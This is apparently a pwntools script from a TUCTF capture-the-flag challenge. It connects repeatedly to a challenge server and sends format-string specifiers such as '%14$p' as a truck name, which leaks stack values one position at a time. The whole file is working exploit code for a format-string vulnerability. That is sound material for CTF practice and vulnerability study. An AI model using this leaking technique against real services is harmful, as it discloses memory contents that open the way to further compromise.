from pwn import *

HOST, PORT = "chal.tuctf.com", 30008
context.log_level = "error"

for pos in range(14, 26):
    io = remote(HOST, PORT)

    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"Truck name: ")
    io.sendline(f"%{pos}$p".encode())

    io.recvuntil(b"> ")
    io.sendline(b"2")

    data = io.recvuntil(b"> ")
    print(f"[{pos}] {data.decode(errors='replace').splitlines()[1]}")

    io.close()
